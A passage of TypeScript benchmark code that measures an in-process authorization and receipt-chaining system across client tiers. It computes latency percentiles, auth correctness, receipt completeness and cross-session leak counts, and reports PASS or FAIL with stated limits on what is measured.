  commitReceipt(
    'client-1',
    'student',
    'client-1',
    'reconnect_verify',
    reconnectPipe.decision,
    reconnectPipe.decision === 'ALLOW' ? 200 : 403,
    reconnectPipe.ruleId,
    `restored_gravity=${probeBox.gravity}`,
  );
  totalDecisions += 1;
  if (reconnectPipe.decision === 'ALLOW') expectedDecisionsMatched += 1;

  const chainIntact = verifyWorkspaceReceiptChain(receipts);
  const disconnectRecoveryPassed =
    probeBox.connected && probeBox.gravity === savedGravity && reconnectPipe.decision === 'ALLOW' && chainIntact;

  const memAfter =
    typeof process !== 'undefined' && typeof process.memoryUsage === 'function'
      ? process.memoryUsage().heapUsed
      : 0;
  const memoryDeltaMb = Number((Math.max(0, memAfter - memBefore) / (1024 * 1024)).toFixed(3));

  const sorted = [...latenciesUs].sort((a, b) => a - b);
  const avg = Math.max(0.05, sorted.reduce((acc, v) => acc + v, 0) / Math.max(1, sorted.length));
  const p95 = sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * 0.95))] || avg;
  const p99 = sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * 0.99))] || avg;

  const authCorrectnessPct = Number(((expectedDecisionsMatched / Math.max(1, totalDecisions)) * 100).toFixed(2));
  const receiptCompletenessPct =
    chainIntact && receipts.length === totalDecisions ? 100 : 0;

  const verdict: 'PASS' | 'FAIL' =
    authCorrectnessPct === 100 &&
    receiptCompletenessPct === 100 &&
    crossSessionLeaks === 0 &&
    disconnectRecoveryPassed
      ? 'PASS'
      : 'FAIL';

  return {
    benchmarkId: CONCURRENT_BENCHMARK_ID,
    clientCount: safeClients,
    scenarioLabel: getScenarioLabel(safeClients),
    totalActions: totalDecisions,
    authorizedActions,
    unauthorizedProbes,
    avgLatencyUs: Number(avg.toFixed(2)),
    p95LatencyUs: Number(p95.toFixed(2)),
    p99LatencyUs: Number(p99.toFixed(2)),
    throughputOpsSec: Math.round(1_000_000 / avg),
    authCorrectnessPct,
    receiptCompletenessPct,
    crossSessionLeaks,
    disconnectRecoveryPassed,
    memoryDeltaMb,
    verdict,
    claimsBoundary:
      'In-process concurrent governance benchmark (isolated workspace state + RFC-8785 in-memory receipt chaining). Production deployments add network transport, auth middleware, durable database writes, and external LLM inference latency.',
    executedAtIso: new Date().toISOString(),
  };
}

export function runConcurrentGovernanceMatrix(
  clientTiers: readonly number[] = [1, 5, 30, 100],
): ConcurrentGovernanceMatrixReport {
  const tiers = clientTiers.map((n) => runConcurrentGovernanceBenchmark(n));
  return {
    schema: 'veklom.concurrent.governance.matrix.v1',
    benchmarkId: CONCURRENT_BENCHMARK_ID,
    tiers,
    allTiersPassed: tiers.every((t) => t.verdict === 'PASS'),
    claimsBoundary:
      'Measures local in-process governance scalability across 1, 5, 30, and 100 isolated boxes. Does not claim full production cluster throughput under real network, database, or AI inference loads.',
    executedAtIso: new Date().toISOString(),
  };
}
